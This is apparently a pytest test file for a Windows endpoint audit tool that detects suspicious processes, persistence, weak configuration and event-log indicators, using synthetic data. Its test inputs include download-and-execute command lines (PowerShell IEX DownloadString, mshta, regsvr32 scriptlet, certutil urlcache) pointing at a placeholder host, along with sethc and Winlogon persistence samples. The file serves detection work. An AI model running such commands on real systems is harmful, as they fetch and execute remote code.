"""Endpoint audit modules (Phase 7). All host data here is synthetic."""

from __future__ import annotations

import sys
from collections.abc import Callable
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path

import pytest
from tests.fakes import SCENARIOS

from albiz.application.orchestrator import ScanOrchestrator
from albiz.application.tasks import TaskContext
from albiz.domain.enums import (
    Confidence,
    CoverageState,
    FindingKind,
    ScanProfileKind,
    Severity,
)
from albiz.domain.models import Finding, ModuleResult, ScanProfile, ScanSession
from albiz.infra.errors import PermissionDeniedError
from albiz.infra.process import ProcessResult
from albiz.modules.account_audit import AccountAuditModule, GroupMember, LocalUser
from albiz.modules.common import (
    cmdline_indicators,
    exe_from_command,
    is_staging_path,
    is_unquoted_with_spaces,
    lookalike_of,
    safe_cmdline,
)
from albiz.modules.event_log import EventLogModule, EventQueryResult, EventRecord
from albiz.modules.network_audit import (
    Connection,
    ConnectionSnapshot,
    FirewallProfile,
    NetworkAuditModule,
)
from albiz.modules.process_audit import ProcessAuditModule, ProcessInfo, ProcessSnapshot
from albiz.modules.security_config import (
    K_LLMNR,
    K_LSA,
    K_POLICIES,
    K_RDP_TCP,
    K_SECUREBOOT,
    K_SMB1_CLIENT,
    K_TS,
    K_WDIGEST,
    SecurityConfigModule,
    VolumeProtection,
)
from albiz.modules.startup_audit import AutostartEntry, Collected, StartupAuditModule
from albiz.platform.windows.adapter import WindowsPlatformAdapter
from albiz.platform.windows.signatures import SignatureInfo

WIN = r"C:\Windows"


def run(module: object, scenario: str = "win11_25h2_pro_limited_admin") -> ModuleResult:
    reg, nat = SCENARIOS[scenario]
    h = WindowsPlatformAdapter(reg, nat).host_info()
    mid = module.module_id  # type: ignore[attr-defined]
    profile = ScanProfile(
        kind=ScanProfileKind.CUSTOM, role=h.role, module_ids=(mid,), max_workers=1, low_impact=True
    )
    s = ScanSession(host=h, profile=profile, albiz_version="t").authorize("tester")
    return ScanOrchestrator(s, {mid: lambda: module}).run(TaskContext()).results[0]  # type: ignore[return-value,arg-type]


def states(r: ModuleResult) -> dict[str, CoverageState]:
    return {c.check_id.split(".", 1)[1]: c.state for c in r.coverage}


def cats(r: ModuleResult) -> list[str]:
    return sorted(f.category for f in r.findings)


def one(r: ModuleResult, category: str) -> Finding:
    (f,) = [f for f in r.findings if f.category == category]
    return f


@pytest.fixture(autouse=True)
def _systemroot(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("SYSTEMROOT", WIN)


# ------------------------------------------------------------------ common


class TestCommon:
    @pytest.mark.parametrize(
        ("cmd", "expected"),
        [
            (
                "powershell.exe -NoP -W Hidden -enc " + "A" * 40,
                ["PowerShell encoded command", "PowerShell hidden window"],
            ),
            (
                "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x.invalid')\"",
                ["PowerShell download-and-execute"],
            ),
            ("mshta.exe https://x.invalid/a.hta", ["MSHTA running remote or inline script"]),
            (
                "regsvr32 /s /n /u /i:http://x.invalid/a.sct scrobj.dll",
                ["REGSVR32 remote scriptlet"],
            ),
            ("certutil.exe -urlcache -f http://x.invalid/a a.exe", ["CERTUTIL download or decode"]),
            ("powershell.exe -File C:\\Scripts\\backup.ps1", []),
            ("C:\\Program Files\\App\\app.exe --enc utf8", []),
        ],
    )
    def test_cmdline_indicators(self, cmd: str, expected: list[str]) -> None:
        assert cmdline_indicators(cmd) == expected

    def test_paths(self) -> None:
        assert is_staging_path(r"C:\Users\u\AppData\Local\Temp\x.exe")
        assert is_staging_path(r"C:\Users\u\Downloads\setup.exe")
        assert not is_staging_path(r"C:\Program Files\App\app.exe")
        assert not is_staging_path(None)
        assert exe_from_command('"C:\\Program Files\\A\\a.exe" -x') == "C:\\Program Files\\A\\a.exe"
        assert exe_from_command("C:\\Program Files\\A\\a.exe -x") == "C:\\Program Files\\A\\a.exe"
        assert is_unquoted_with_spaces("C:\\Program Files\\A B\\svc.exe -k")
        assert not is_unquoted_with_spaces('"C:\\Program Files\\A\\svc.exe"')
        assert not is_unquoted_with_spaces("C:\\Windows\\System32\\svchost.exe -k netsvcs")

    def test_lookalike(self) -> None:
        assert lookalike_of("svch0st.exe") == "svchost.exe"
        assert lookalike_of("lsas.exe") == "lsass.exe"
        assert lookalike_of("svchost.exe") is None
        assert lookalike_of("chrome.exe") is None

    def test_cmdline_redaction(self) -> None:
        out = safe_cmdline("tool.exe --password=hunter2 " + "x" * 1000)
        assert out is not None and "hunter2" not in out and len(out) <= 512


# ---------------------------------------------------------------- process


@dataclass
class FakeProcs:
    procs: list[ProcessInfo]
    denied: int = 0

    def snapshot(self, cancel: Callable[[], None]) -> ProcessSnapshot:
        return ProcessSnapshot(list(self.procs), self.denied)


@dataclass
class FakeVerifier:
    statuses: dict[str, str] = field(default_factory=dict)

    def verify(self, paths: list[Path]) -> dict[str, object]:
        return {
            str(p): SignatureInfo(str(p), self.statuses.get(str(p), "Valid"), "", None)
            for p in paths
        }


class TestProcessAudit:
    def test_benign_system_is_quiet(self) -> None:
        procs = [
            ProcessInfo(1, 0, "svchost.exe", WIN + r"\System32\svchost.exe", "svchost -k x"),
            ProcessInfo(2, 1, "app.exe", r"C:\Program Files\App\app.exe", "app.exe"),
            ProcessInfo(4, 0, "System", None, None),
        ]
        r = run(ProcessAuditModule(FakeProcs(procs, denied=1), FakeVerifier()))
        assert not r.findings
        assert states(r)["processes"] is CoverageState.PARTIAL  # denied process counted
        assert states(r)["signatures"] is CoverageState.COMPLETED

    def test_masquerading_and_lookalike(self) -> None:
        procs = [
            ProcessInfo(9, 1, "svchost.exe", r"C:\Users\u\AppData\Roaming\svchost.exe", ""),
            ProcessInfo(10, 1, "svch0st.exe", r"C:\ProgramData\svch0st.exe", ""),
        ]
        r = run(ProcessAuditModule(FakeProcs(procs), FakeVerifier()))
        f = one(r, "process_masquerading")
        assert f.severity is Severity.HIGH and f.kind is FindingKind.SUSPICIOUS_INDICATOR
        assert one(r, "process_lookalike").confidence is Confidence.LOW

    def test_cmdline_and_staging_and_signature(self) -> None:
        exe = r"C:\Users\u\Downloads\tool.exe"
        procs = [
            ProcessInfo(
                5,
                1,
                "powershell.exe",
                WIN + r"\System32\WindowsPowerShell\v1.0"
                r"\powershell.exe",
                "powershell -w hidden -enc " + "A" * 40,
            ),
            ProcessInfo(6, 1, "tool.exe", exe, "tool.exe"),
        ]
        r = run(ProcessAuditModule(FakeProcs(procs), FakeVerifier({exe: "NotSigned"})))
        assert cats(r) == ["process_cmdline", "process_signature", "process_staging_path"]
        assert one(r, "process_cmdline").severity is Severity.HIGH  # two indicators

    def test_no_verifier(self) -> None:
        r = run(ProcessAuditModule(FakeProcs([]), None))
        assert states(r)["signatures"] is CoverageState.UNSUPPORTED


# ---------------------------------------------------------------- startup


@dataclass
class FakeStartup:
    run: list[AutostartEntry] = field(default_factory=list)
    tasks: list[AutostartEntry] = field(default_factory=list)
    svcs: list[AutostartEntry] = field(default_factory=list)
    logon: dict[str, str] = field(
        default_factory=lambda: {
            "Shell": "explorer.exe",
            "Userinit": "C:\\Windows\\system32\\userinit.exe,",
        }
    )
    ifeo: dict[str, str] = field(default_factory=dict)
    missing: set[str] = field(default_factory=set)
    tasks_denied: int = 0

    def run_keys(self) -> Collected[AutostartEntry]:
        return Collected(self.run)

    def startup_folders(self) -> Collected[AutostartEntry]:
        return Collected()

    def scheduled_tasks(self, cancel: Callable[[], None]) -> Collected[AutostartEntry]:
        return Collected(self.tasks, self.tasks_denied)

    def services(self, cancel: Callable[[], None]) -> Collected[AutostartEntry]:
        return Collected(self.svcs)

    def winlogon(self) -> dict[str, str]:
        return self.logon

    def ifeo_debuggers(self) -> dict[str, str]:
        return self.ifeo

    def exists(self, path: str) -> bool:
        return path not in self.missing


def entry(src: str, name: str, cmd: str, **kw: bool) -> AutostartEntry:
    return AutostartEntry(src, "loc", name, cmd, **kw)


class TestStartupAudit:
    def test_clean_defaults(self) -> None:
        fs = FakeStartup(run=[entry("registry", "App", '"C:\\Program Files\\App\\app.exe" -m')])
        r = run(StartupAuditModule(fs))
        assert not r.findings
        assert states(r)["startup_folders"] is CoverageState.NOT_APPLICABLE

    def test_suspicious_entries(self) -> None:
        fs = FakeStartup(
            run=[
                entry("registry", "Updater", "powershell -w hidden -enc " + "Q" * 40),
                entry("registry", "Off", "powershell -enc " + "Q" * 40, enabled=False),
                entry(
                    "registry",
                    "Gone",
                    "C:\\Old\\gone.exe",
                ),
            ],
            svcs=[
                entry("service", "BadSvc", "C:\\Users\\u\\AppData\\Local\\Temp\\s.exe"),
                entry("service", "Unq", "C:\\Program Files\\Vendor App\\svc.exe -k"),
                entry("service", "Manual", "C:\\Users\\Public\\m.exe", auto_start=False),
            ],
            missing={"C:\\Old\\gone.exe"},
            tasks_denied=3,
        )
        r = run(StartupAuditModule(fs))
        assert cats(r) == [
            "startup_cmdline",
            "startup_orphaned",
            "startup_staging_path",
            "startup_unquoted_service",
        ]
        assert one(r, "startup_staging_path").severity is Severity.HIGH  # service
        assert one(r, "startup_unquoted_service").kind is FindingKind.VULNERABILITY
        assert states(r)["scheduled_tasks"] is CoverageState.PARTIAL

    def test_winlogon_and_ifeo(self) -> None:
        fs = FakeStartup(
            logon={
                "Shell": "explorer.exe, C:\\x\\evil.exe",
                "Userinit": "C:\\Windows\\system32\\userinit.exe,",
            },
            ifeo={"sethc.exe": "cmd.exe", "devtool.exe": "vsjitdebugger.exe"},
        )
        r = run(StartupAuditModule(fs))
        assert cats(r) == ["startup_ifeo", "startup_ifeo", "startup_winlogon"]
        sethc = next(f for f in r.findings if f.affected_resource == "sethc.exe")
        assert sethc.severity is Severity.HIGH and sethc.confidence is Confidence.HIGH


# ---------------------------------------------------------------- network


@dataclass
class FakeNet:
    profiles: list[FirewallProfile]
    conns: list[Connection] = field(default_factory=list)
    unattributed: int = 0

    def firewall_profiles(self) -> list[FirewallProfile]:
        return self.profiles

    def connections(self) -> ConnectionSnapshot:
        return ConnectionSnapshot(self.conns, self.unattributed)


ON = [FirewallProfile(n, True, 0) for n in ("Domain", "Private", "Public")]


class TestNetworkAudit:
    def test_healthy(self) -> None:
        conns = [
            Connection("0.0.0.0", 135, None, None, "LISTEN", 900, "svchost.exe"),
            Connection("127.0.0.1", 6379, None, None, "LISTEN", 901, "redis.exe"),
        ]
        r = run(NetworkAuditModule(FakeNet(ON, conns)))
        assert not r.findings and states(r)["connections"] is CoverageState.COMPLETED

    def test_firewall_off_and_exposed(self) -> None:
        profiles = [
            FirewallProfile("Domain", True, 0),
            FirewallProfile("Private", True, 2),
            FirewallProfile("Public", False, 0),
        ]
        dl = r"C:\Users\u\Downloads\rat.exe"
        conns = [
            Connection("0.0.0.0", 23, None, None, "LISTEN", 5, "tlntsvr.exe"),
            Connection("::", 23, None, None, "LISTEN", 5, "tlntsvr.exe"),
            Connection("10.0.0.2", 50000, "203.0.113.9", 443, "ESTABLISHED", 7, "rat.exe", dl),
            Connection("10.0.0.2", 50001, "203.0.113.9", 443, "ESTABLISHED", 7, "rat.exe", dl),
        ]
        r = run(NetworkAuditModule(FakeNet(profiles, conns, unattributed=1)))
        assert cats(r) == [
            "network_exposed_service",
            "network_firewall",
            "network_firewall",
            "network_staging_process",
        ]
        assert states(r)["connections"] is CoverageState.PARTIAL

    def test_server_exposure_is_lower(self) -> None:
        conns = [Connection("0.0.0.0", 5985, None, None, "LISTEN", 5, "svchost.exe")]
        r = run(NetworkAuditModule(FakeNet(ON, conns)), "server_2022_dc")
        assert one(r, "network_exposed_service").severity is Severity.LOW


# ---------------------------------------------------------------- accounts


@dataclass
class FakeAccounts:
    users: list[LocalUser]
    admins: list[GroupMember]

    def local_users(self) -> list[LocalUser]:
        return self.users

    def administrators(self) -> list[GroupMember]:
        return self.admins


def user(name: str, rid: int, disabled: bool = False, pw: bool = True) -> LocalUser:
    return LocalUser(name, f"S-1-5-21-1-2-3-{rid}", disabled, pw, True)


class TestAccountAudit:
    def test_defaults_are_quiet(self) -> None:
        fa = FakeAccounts(
            [
                user("Administrator", 500, True),
                user("Guest", 501, True, pw=False),
                user("alice", 1001),
            ],
            [GroupMember("H", "Administrator"), GroupMember("H", "alice")],
        )
        r = run(AccountAuditModule(fa))
        assert not r.findings  # disabled Guest without password is the Windows default

    def test_risky_accounts(self) -> None:
        fa = FakeAccounts(
            [
                user("Administrator", 500),
                user("Guest", 501),
                user("bob", 1002, pw=False),
                user("c", 1003),
                user("d", 1004),
            ],
            [GroupMember("H", n) for n in ("Administrator", "bob", "c", "d")],
        )
        r = run(AccountAuditModule(fa))
        assert cats(r) == [
            "account_builtin_admin",
            "account_guest",
            "account_many_admins",
            "account_no_password",
        ]

    def test_domain_controller_not_applicable(self) -> None:
        r = run(AccountAuditModule(FakeAccounts([], [])), "server_2022_dc")
        assert set(states(r).values()) == {CoverageState.NOT_APPLICABLE}


# ------------------------------------------------------------------ config


HARDENED: dict[str, dict[str, object] | None] = {
    K_POLICIES: {"EnableLUA": 1, "ConsentPromptBehaviorAdmin": 5},
    K_SMB1_CLIENT: None,
    K_TS: {"fDenyTSConnections": 1},
    K_RDP_TCP: {"UserAuthentication": 1},
    K_SECUREBOOT: {"UEFISecureBootEnabled": 1},
    K_LSA: {"RunAsPPL": 2},
    K_WDIGEST: {},
    K_LLMNR: {"EnableMulticast": 0},
}


@dataclass
class FakeConfig:
    keys: dict[str, dict[str, object] | None]
    volume: VolumeProtection | None = field(default_factory=lambda: VolumeProtection("C:", True))
    bitlocker_denied: bool = False

    def read_values(self, key: str) -> dict[str, object] | None:
        return self.keys.get(key)

    def system_volume_protection(self) -> VolumeProtection | None:
        if self.bitlocker_denied:
            raise PermissionDeniedError("WMI access denied")
        return self.volume


class TestSecurityConfig:
    def test_hardened_host(self) -> None:
        r = run(SecurityConfigModule(FakeConfig(dict(HARDENED))))
        assert not r.findings
        assert set(states(r).values()) == {CoverageState.COMPLETED}

    def test_weak_host(self) -> None:
        keys = dict(HARDENED) | {
            K_POLICIES: {"EnableLUA": 0},
            K_SMB1_CLIENT: {"Start": 2},
            K_TS: {"fDenyTSConnections": 0},
            K_RDP_TCP: {"UserAuthentication": 0},
            K_SECUREBOOT: {"UEFISecureBootEnabled": 0},
            K_LSA: {},
            K_WDIGEST: {"UseLogonCredential": 1},
            K_LLMNR: None,
        }
        r = run(SecurityConfigModule(FakeConfig(keys, VolumeProtection("C:", False))))
        assert cats(r) == [
            "config_bitlocker",
            "config_llmnr",
            "config_lsa",
            "config_rdp",
            "config_secure_boot",
            "config_smb1",
            "config_uac",
            "config_wdigest",
        ]
        assert one(r, "config_smb1").kind is FindingKind.VULNERABILITY

    def test_bitlocker_denied_is_not_compliant(self) -> None:
        r = run(SecurityConfigModule(FakeConfig(dict(HARDENED), bitlocker_denied=True)))
        assert states(r)["bitlocker"] is CoverageState.PERMISSION_DENIED
        assert not r.findings

    def test_legacy_bios(self) -> None:
        r = run(SecurityConfigModule(FakeConfig(dict(HARDENED) | {K_SECUREBOOT: None})))
        assert states(r)["secure_boot"] is CoverageState.NOT_APPLICABLE
        assert one(r, "config_secure_boot").kind is FindingKind.INFORMATIONAL


# --------------------------------------------------------------- event log


T = datetime(2026, 12, 1, tzinfo=UTC)


@dataclass
class FakeEvents:
    logs: dict[str, list[EventRecord]]
    denied: set[str] = field(default_factory=set)

    def query(
        self, log: str, event_ids: tuple[int, ...], days: int, max_events: int
    ) -> EventQueryResult:
        if log in self.denied:
            raise PermissionDeniedError(f"{log} requires administrator rights")
        ev = [e for e in self.logs.get(log, []) if e.event_id in event_ids]
        return EventQueryResult(ev[:max_events], len(ev) > max_events)


class TestEventLog:
    def test_non_admin_security_denied(self) -> None:
        r = run(EventLogModule(FakeEvents({}, denied={"Security"})))
        st = states(r)
        assert st["security_log"] is CoverageState.PERMISSION_DENIED
        assert st["system_log"] is CoverageState.COMPLETED
        assert not r.findings

    def test_indicators(self) -> None:
        sec = [
            EventRecord(4625, T, {"TargetUserName": "admin", "IpAddress": "198.51.100.7"})
            for _ in range(25)
        ]
        sec += [
            EventRecord(1102, T, {"SubjectUserName": "x"}),
            EventRecord(4732, T, {"TargetSid": "S-1-5-32-544", "MemberSid": "S-1-5-21-9"}),
            EventRecord(4732, T, {"TargetSid": "S-1-5-32-555"}),
            EventRecord(4720, T, {"TargetUserName": "newbie"}),
        ]
        sysl = [
            EventRecord(7045, T, {"ServiceName": "Upd", "ImagePath": r"C:\Windows\Temp\u.exe"}),
            EventRecord(7045, T, {"ServiceName": "Ok", "ImagePath": r"C:\Program Files\o.exe"}),
        ]
        dfn = [EventRecord(5001, T)]
        r = run(
            EventLogModule(
                FakeEvents(
                    {
                        "Security": sec,
                        "System": sysl,
                        "Microsoft-Windows-Windows Defender/Operational": dfn,
                    }
                )
            )
        )
        assert cats(r) == [
            "eventlog_account_created",
            "eventlog_admin_added",
            "eventlog_cleared",
            "eventlog_defender_disabled",
            "eventlog_failed_logons",
            "eventlog_service_installed",
            "eventlog_service_installed",
        ]
        bad = next(f for f in r.findings if f.affected_resource == "Upd")
        assert bad.severity is Severity.HIGH and bad.kind is FindingKind.SUSPICIOUS_INDICATOR

    def test_truncation_is_partial(self) -> None:
        sysl = [EventRecord(7045, T, {"ServiceName": f"s{i}"}) for i in range(2001)]
        r = run(EventLogModule(FakeEvents({"System": sysl})))
        assert states(r)["system_log"] is CoverageState.PARTIAL


class FakeRunner:
    def __init__(self, rc: int, out: str = "") -> None:
        self.rc, self.out = rc, out
        self.args: list[str] = []

    def run(self, tool: str, args: list[str], **kw: object) -> ProcessResult:
        self.args = args
        return ProcessResult(self.rc, self.out, "")


class TestWevtutilProvider:
    XML = (
        "<Events><Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><EventID>7045</EventID><TimeCreated SystemTime='2026-12-01T10:00:00.1234567Z'/>"
        "</System><EventData><Data Name='ServiceName'>Çalışan Hizmet</Data>"
        "<Data Name='ImagePath'>C:\\x.exe</Data></EventData></Event></Events>"
    )

    @pytest.mark.skipif(sys.platform != "win32", reason="imports winreg")
    def test_parse_and_errors(self) -> None:
        from albiz.infra.errors import ComponentUnavailableError
        from albiz.platform.windows.endpoint import WindowsEventLogProvider

        runner = FakeRunner(0, self.XML)
        res = WindowsEventLogProvider(runner).query("System", (7045,), 7, 10)  # type: ignore[arg-type]
        (e,) = res.events
        assert e.event_id == 7045 and e.data["ServiceName"] == "Çalışan Hizmet"
        assert e.time is not None and e.time.tzinfo is not None
        assert (
            "/q:*[System[(EventID=7045) and TimeCreated[timediff(@SystemTime) <= 604800000]]]"
            in runner.args
        )
        with pytest.raises(PermissionDeniedError):
            WindowsEventLogProvider(FakeRunner(5)).query("Security", (1,), 7, 10)  # type: ignore[arg-type]
        with pytest.raises(ComponentUnavailableError):
            WindowsEventLogProvider(FakeRunner(15007)).query("Nope", (1,), 7, 10)  # type: ignore[arg-type]

    @pytest.mark.windows
    @pytest.mark.skipif(sys.platform != "win32", reason="Windows only")
    def test_real_providers_read_only(self) -> None:
        from albiz.platform.windows import endpoint as ep

        snap = ep.WindowsProcessProvider().snapshot(lambda: None)
        assert len(snap.processes) > 10
        assert ep.WindowsNetworkProvider().firewall_profiles()
        assert ep.WindowsStartupProvider().scheduled_tasks(lambda: None).items
        assert ep.read_values(r"SOFTWARE\Microsoft\Windows NT\CurrentVersion") is not None
        res = ep.WindowsEventLogProvider().query("System", (7045, 104), 7, 50)
        assert isinstance(res.events, list)
